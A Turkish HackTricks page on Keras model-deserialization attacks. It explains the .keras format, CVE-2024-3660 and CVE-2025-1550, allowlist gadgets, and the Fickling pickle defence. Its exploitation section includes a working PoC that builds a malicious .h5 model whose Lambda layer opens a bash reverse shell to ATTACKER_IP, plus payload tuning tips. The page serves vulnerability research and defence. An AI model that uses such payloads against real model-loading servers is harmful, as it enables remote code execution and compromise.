# <span class="translation-source-anchor" id="keras-model-deserialization-rce-and-gadget-hunting"></span>Keras Model Serileştirme RCE'si ve Gadget Avı

{{#include ../banners/hacktricks-training.md}}

Bu sayfa, Keras model serileştirme çözümleme işlem hattına yönelik pratik istismar tekniklerini özetler, yerel .keras biçiminin iç işleyişini ve saldırı yüzeyini açıklar ve Model Dosyası Güvenlik Açıklarını (MFV'ler) ve düzeltme sonrası gadget'ları bulmak için araştırmacılara yönelik bir araç takımı sunar.

## <span class="translation-source-anchor" id="keras-model-format-internals"></span>.keras model biçiminin iç işleyişi

Bir .keras dosyası, en azından şunları içeren bir ZIP arşividir:<sup>[[1]](#references)</sup>
- metadata.json – genel bilgiler (ör. Keras sürümü)
- config.json – model mimarisi (birincil saldırı yüzeyi)
- model.weights.h5 – HDF5 biçimindeki ağırlıklar

config.json, özyinelemeli serileştirme çözümlemesini yönetir: Keras modülleri içe aktarır, sınıfları/fonksiyonları çözümler ve saldırgan denetimindeki sözlüklerden katmanları/nesneleri yeniden oluşturur.<sup>[[1]](#references)</sup>

Dense katman nesnesi için örnek kod parçacığı:

```json
{
  "module": "keras.layers",
  "class_name": "Dense",
  "config": {
    "units": 64,
    "activation": {
      "module": "keras.activations",
      "class_name": "relu"
    },
    "kernel_initializer": {
      "module": "keras.initializers",
      "class_name": "GlorotUniform"
    }
  }
}
```

Serileştirme çözümlemesi şunları gerçekleştirir:<sup>[[1]](#references)</sup>
- module/class_name anahtarlarından modül içe aktarma ve sembol çözümleme
- from_config(...) çağrısı veya saldırgan denetimindeki kwargs ile oluşturucu çağrısı
- İç içe nesneler üzerinde özyineleme (etkinleştirmeler, başlatıcılar, kısıtlamalar vb.)

Geçmişte bu durum, config.json oluşturan bir saldırgana üç temel yetenek sağlıyordu:<sup>[[1]](#references)</sup>
- Hangi modüllerin içe aktarılacağını denetleme
- Hangi sınıfların/fonksiyonların çözümleneceğini denetleme
- Oluşturuculara/from_config'e hangi kwargs değerlerinin aktarılacağını denetleme

## <span class="translation-source-anchor" id="cve-2024-3660--lambda-layer-bytecode-rce"></span>CVE-2024-3660 – Lambda katmanında bayt kodu RCE'si

Temel neden:
- Eski Lambda serileştirme çözümlemesi, saldırgan denetimindeki marshal edilmiş koddan bir Python fonksiyonunu yeniden oluşturuyordu: `func_load()` yükün base64 kodlamasını çözer, `marshal.loads()` işlevini çağırır ve bir `FunctionType` oluşturur. Ortaya çıkan fonksiyonun bayt kodu, Lambda çağrıldığında çalışır ve 2.13 öncesi etkilenen yükleyiciler eski biçimler için güvenli mod denetimlerini uygulamazdı.<sup>[[3]](#references)[[16]](#references)[[17]](#references)[[18]](#references)</sup>

Yerel bir Keras v3 arşivinde Lambda fonksiyonu, `__lambda__` nesnesi olarak gösterilir; bu nesnenin `code` alanı base64 kodlamalı marshal edilmiş kodu içerir:<sup>[[17]](#references)[[18]](#references)</sup>

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "exploit_lambda",
    "function": {
      "class_name": "__lambda__",
      "config": {
        "code": "<base64(marshal.dumps(function.__code__))>",
        "defaults": null,
        "closure": null
      }
    }
  }
}
```

Mitigation:
- Keras, yerel Keras v3 biçimi için varsayılan olarak `safe_mode=True` uygular. `Lambda` içindeki serileştirilmiş Python lambda'ları, kullanıcı `safe_mode=False` seçeneğini açıkça etkinleştirmediği sürece engellenir; bu koruma eski biçimleri aynı şekilde kapsamaz.<sup>[[1]](#references)[[16]](#references)[[17]](#references)</sup>

Notes:
- Eski biçimler (daha eski HDF5 kayıtları) veya eski kod tabanları modern denetimleri uygulamayabilir; bu nedenle kurbanlar eski yükleyicileri kullanıyorsa “sürüm düşürme” tarzı saldırılar hâlâ işe yarayabilir.

## <span class="translation-source-anchor" id="cve-2025-1550--arbitrary-module-import-in-keras-30038x"></span>CVE-2025-1550 – Keras 3.0.0–3.8.x sürümlerinde rastgele modül içe aktarma

Temel neden:
- `_retrieve_class_or_fn`, `config.json` dosyasındaki saldırgan denetimindeki modül dizelerinde `importlib.import_module(module)` kullandı.
- Etki: Özenle hazırlanmış bir `.keras` arşivi, `Model.load_model()` işlevinin saldırganın seçtiği Python modüllerini ve işlevlerini, içe aktarma sırasında yan etkilere ve saldırgan denetimindeki bağımsız değişkenlere yol açacak şekilde içe aktarmasına neden olabilirdi; `safe_mode=True` olsa bile.<sup>[[1]](#references)[[4]](#references)</sup>

İstismar fikri:

```json
{
  "module": "maliciouspkg",
  "class_name": "Danger",
  "config": {"arg": "val"}
}
```

Güvenlik iyileştirmeleri (Keras ≥ 3.9):<sup>[[1]](#references)[[2]](#references)</sup>
- Modül izin listesi: İçe aktarmalar resmi ekosistem modülleriyle kısıtlanır: keras, keras_hub, keras_cv, keras_nlp
- Varsayılan olarak güvenli kip: safe_mode=True, güvenli olmayan Lambda serileştirilmiş işlevlerinin yüklenmesini engeller
- Temel tür denetimi: Serileştirmeden çıkarılan nesneler beklenen türlerle eşleşmelidir

## <span class="translation-source-anchor" id="practical-exploitation-tensorflow-keras-hdf5-h5-lambda-rce"></span>Uygulamada istismar: TensorFlow-Keras HDF5 (.h5) Lambda RCE

Eski TensorFlow-Keras dağıtımları HDF5 model dosyalarını (`.h5`) hâlâ kabul ediyor olabilir. Bir saldırgan, sunucunun daha sonra yüklediği veya çıkarım yaptığı bir modeli yükleyebiliyorsa, güvenlik açığı bulunan bir yükleyici saldırgan denetimindeki Python kodunu içeren bir Lambda katmanını serileştirmeden çıkarabilir; bu kod daha sonra uygulamanın model iş akışında çalıştırılabilir.<sup>[[3]](#references)[[7]](#references)[[16]](#references)</sup>

Hedef modeli çağırdığında ters kabuk çalıştıran kötü amaçlı bir .h5 oluşturmak için minimal PoC:

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
    return x

m = tf.keras.Sequential()
m.add(tf.keras.layers.Input(shape=(64,)))
m.add(tf.keras.layers.Lambda(exploit))
m.compile()
m.save("exploit.h5")  # legacy HDF5 container
```

Notlar ve güvenilirlik ipuçları:
- Tetiklenme noktaları biçime ve iş akışına göre değişir; atıfta bulunulan yazıda yükün tahmin sırasında iki kez çalıştığı gözlemlenmiştir. Yan etkilerin tekrarlanabileceğini varsayın ve yükleri idempotent olacak şekilde hazırlayın.<sup>[[7]](#references)</sup>
- Sürüm sabitleme: Serileştirme uyumsuzluklarını önlemek için kurbanın TF/Keras/Python sürümlerini eşleştirin. Örneğin, hedef Python 3.8 ve TensorFlow 2.13.1 kullanıyorsa yapıtları bu ortamda oluşturun.<sup>[[7]](#references)</sup>
- Ortamı hızlıca çoğaltma:

```dockerfile
FROM python:3.8-slim
RUN pip install tensorflow-cpu==2.13.1
```

- Doğrulama: os.system("ping -c 1 YOUR_IP") gibi zararsız bir yük, ters kabuğa geçmeden önce çalıştırmayı doğrulamaya yardımcı olur (ör. tcpdump ile ICMP trafiğini gözlemleyin).<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="post-fix-gadget-surface-inside-allowlist"></span>Düzeltme sonrası izin listesi içindeki gadget yüzeyi

Keras modül izin listesi ve güvenli kip etkin olsa bile izin verilen çağrılabilir nesneler yan etkilere yol açabilir. Örneğin `keras.utils.get_file`, bir URL'den dosya indirip yapılandırılmış önbellek konumuna yazar; bu nedenle gadget analizi için değerlendirilebilir.<sup>[[1]](#references)[[19]](#references)</sup>

Aday Lambda yapılandırması (çağrı imzasını kontrollü bir testte doğrulayın):

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "dl",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/artifact.bin",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}
```

Önemli kısıtlama:
- `Lambda.call()`, model girdisini her zaman ilk konumsal bağımsız değişken olarak, yapılandırılmış `arguments` değerlerini ise anahtar sözcüklü bağımsız değişkenler olarak iletir. `get_file` için bu konumsal değer `fname`'i doldurur; tensör/yol uyuşmazlığı, herhangi bir indirme başlamadan bu adayın başarısız olmasına yol açabilir; dolayısıyla çalışacağı garanti edilen bir gadget değildir.<sup>[[1]](#references)[[16]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="ml-pickle-import-allowlisting-for-aiml-models-fickling"></span>Yapay zekâ/ML modelleri için ML pickle içe aktarma izin listesi (Fickling)

Birçok yapay zekâ/ML model biçimi (PyTorch `.pt`/`.pth`/`.ckpt`, joblib/scikit-learn yapıtları ve diğer Python tabanlı biçimler) Python pickle verileri içerir. Yukarıdaki eski Keras Lambda yolu bunun yerine marshal edilmiş işlev bayt kodunu kullanır; bu nedenle ayrı bir serileştirme çözme riski oluşturur. Pickle işlem kodları, serileştirme çözme sırasında modelin kurcalanması veya uzaktan kod yürütme (RCE) de dâhil olmak üzere saldırganın denetimindeki davranışları tetikleyebilir; basit tarayıcılar yeni veya listelenmemiş tehlikeli içe aktarmaları gözden kaçırabilir.<sup>[[7]](#references)[[8]](#references)[[14]](#references)[[18]](#references)</sup>

Uygulanabilir ve hata durumunda güvenli kalan bir savunma, Python’ın pickle serileştirme çözücüsüne kanca ekleyip serileştirme çözme sırasında yalnızca incelenmiş, zararsız ML ile ilgili içe aktarmalara izin vermektir. Trail of Bits’in Fickling’i bu politikayı uygular ve binlerce herkese açık Hugging Face pickle dosyasından derlenmiş, özenle seçilmiş bir ML içe aktarma izin listesiyle birlikte sunulur.<sup>[[8]](#references)[[13]](#references)</sup>

“Güvenli” içe aktarmalara ilişkin güvenlik modeli (araştırma ve uygulamadan çıkarılan temel ilkeler): Bir pickle tarafından kullanılan içe aktarılan semboller aynı anda şunları yapmamalıdır:<sup>[[8]](#references)</sup>
- Kod yürütmemeli veya yürütülmesine neden olmamalı (derlenmiş/kaynak kod nesneleri, kabuk komutları çalıştırma, kancalar vb. olmamalı)
- Keyfî öznitelikleri veya öğeleri almamalı/ayarlamamalı
- Pickle sanal makinesinden başka Python nesnelerini içe aktarmamalı veya bunlara referans elde etmemeli
- Dolaylı yoldan bile ikincil serileştirme çözücüleri (ör. marshal, iç içe pickle) tetiklememeli

Fickling’in korumalarını süreç başlangıcında mümkün olduğunca erken etkinleştirin; böylece çerçevelerin gerçekleştirdiği tüm pickle yüklemeleri (torch.load, joblib.load vb.) denetlenir:<sup>[[9]](#references)</sup>

```python
import fickling
# Sets global hooks on the stdlib pickle module
fickling.hook.activate_safe_ml_environment()
```

Kullanım ipuçları:
- Gerektiğinde kancaları geçici olarak devre dışı bırakıp yeniden etkinleştirebilirsiniz:<sup>[[9]](#references)</sup>

```python
fickling.hook.deactivate_safe_ml_environment()
# ... load fully trusted files only ...
fickling.hook.activate_safe_ml_environment()
```

- Bilinen ve güvenilir bir model engellenirse, sembolleri inceledikten sonra ortamınızın izin listesini genişletin:<sup>[[9]](#references)</sup>

```python
fickling.hook.activate_safe_ml_environment(also_allow=[
    "package.subpackage.safe_symbol",
    "another.safe.import",
])
```

- Daha ayrıntılı denetim tercih ederseniz Fickling, genel amaçlı çalışma zamanı korumaları da sunar:<sup>[[9]](#references)</sup>
  - tüm pickle.load() çağrılarında denetimleri zorunlu kılmak için fickling.always_check_safety()
  - kapsamlı denetim için with fickling.check_safety():
  - tek seferlik denetimler için fickling.load(path) / fickling.is_likely_safe(path)

- Mümkün olduğunda pickle olmayan model biçimlerini (ör. SafeTensors) tercih edin.<sup>[[15]](#references)</sup> Pickle kabul etmeniz gerekiyorsa yükleyicileri en az ayrıcalıkla ve ağa dış bağlantı olmadan çalıştırın, ayrıca izin listesini uygulayın.

İzin listesi öncelikli bu stratejinin, uyumluluğu yüksek tutarken yaygın ML pickle istismar yollarını etkili biçimde engellediği gösterilmiştir. ToB’nin kıyaslama testinde Fickling, sentetik kötü amaçlı dosyaların %100’ünü işaretledi ve popüler Hugging Face depolarındaki temiz dosyaların yaklaşık %99’una izin verdi.<sup>[[8]](#references)[[10]](#references)</sup>


## <span class="translation-source-anchor" id="researcher-toolkit"></span>Araştırmacı araç seti

1) İzin verilen modüllerde sistematik gadget keşfi

keras, keras_nlp, keras_cv ve keras_hub genelindeki aday çağrılabilirleri listeleyin ve dosya/ağ/süreç/ortam yan etkisi olanlara öncelik verin.<sup>[[1]](#references)</sup>

<details>
<summary>İzin verilen Keras modüllerindeki potansiyel olarak tehlikeli çağrılabilirleri listeleyin</summary>

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

</details>

2) Doğrudan serileştirme kaldırma testi (.keras arşivi gerekmez)

Kabul edilen parametreleri öğrenmek ve yan etkileri gözlemlemek için hazırlanmış sözlükleri doğrudan Keras serileştirme kaldırıcılarına verin.<sup>[[1]](#references)</sup>

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) Sürümler arası inceleme ve biçimler

Keras, farklı koruma önlemleri ve biçimlere sahip birden çok kod tabanında/dönemde bulunur:<sup>[[1]](#references)</sup>
- TensorFlow yerleşik Keras: tensorflow/python/keras (eski; kaldırılması planlanıyor)
- tf-keras: ayrı olarak sürdürülüyor
- Çoklu arka uçlu Keras 3 (resmî): yerel .keras biçimini kullanıma sundu

Gerilemeleri veya eksik korumaları ortaya çıkarmak için testleri farklı kod tabanlarında ve biçimlerde (.keras ve eski HDF5) tekrarlayın.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Keras Modeli Serileştirme Kaldırmada Güvenlik Açıklarını Araştırma (huntr blogu)](https://blog.huntr.com/hunting-vulnerabilities-in-keras-model-deserialization)
- [2] [Keras PR #20751 – Serileştirmeye denetimler eklendi](https://github.com/keras-team/keras/pull/20751)
- [3] [CVE-2024-3660 – Keras Lambda serileştirme kaldırma yoluyla uzaktan kod yürütme](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
- [4] [CVE-2025-1550 – Keras'ta rastgele modül içe aktarma (≤ 3.8)](https://nvd.nist.gov/vuln/detail/CVE-2025-1550)
- [5] [huntr raporu – rastgele içe aktarma #1](https://huntr.com/bounties/135d5dcd-f05f-439f-8d8f-b21fdf171f3e)
- [6] [huntr raporu – rastgele içe aktarma #2](https://huntr.com/bounties/6fcca09c-8c98-4bc5-b32c-e883ab3e4ae3)
- [7] [HTB Artificial – TensorFlow .h5 Lambda RCE ile root erişimi](https://0xdf.gitlab.io/2025/10/25/htb-artificial.html)
- [8] [Trail of Bits blogu – Fickling'in yeni AI/ML pickle dosyası tarayıcısı](https://blog.trailofbits.com/2025/09/16/ficklings-new-ai/ml-pickle-file-scanner/)
- [9] [Fickling – AI/ML ortamlarını güvenli hâle getirme (README)](https://github.com/trailofbits/fickling#securing-aiml-environments)
- [10] [Fickling pickle tarama kıyaslama külliyatı](https://github.com/trailofbits/fickling/tree/master/pickle_scanning_benchmark)
- [11] [Picklescan](https://github.com/mmaitre314/picklescan)
- [12] [ModelScan](https://github.com/protectai/modelscan)
- [13] [model-unpickler](https://github.com/goeckslab/model-unpickler)
- [14] [Sleepy Pickle saldırılarının arka planı](https://blog.trailofbits.com/2024/06/11/exploiting-ml-models-with-pickle-file-attacks-part-1/)
- [15] [SafeTensors projesi](https://github.com/safetensors/safetensors)
- [16] [CERT/CC VU#253266 – Keras 2 Lambda Katmanları İsteğe Bağlı Kod Enjeksiyonuna İzin Veriyor](https://kb.cert.org/vuls/id/253266)
- [17] [Keras Lambda katmanı kaynak kodu (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/layers/core/lambda_layer.py)
- [18] [Keras Python yardımcı programları kaynak kodu (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/utils/python_utils.py)
- [19] [Keras `get_file` API'si](https://keras.io/api/utils/python_utils/#get_file-function)

{{#include ../banners/hacktricks-training.md}}
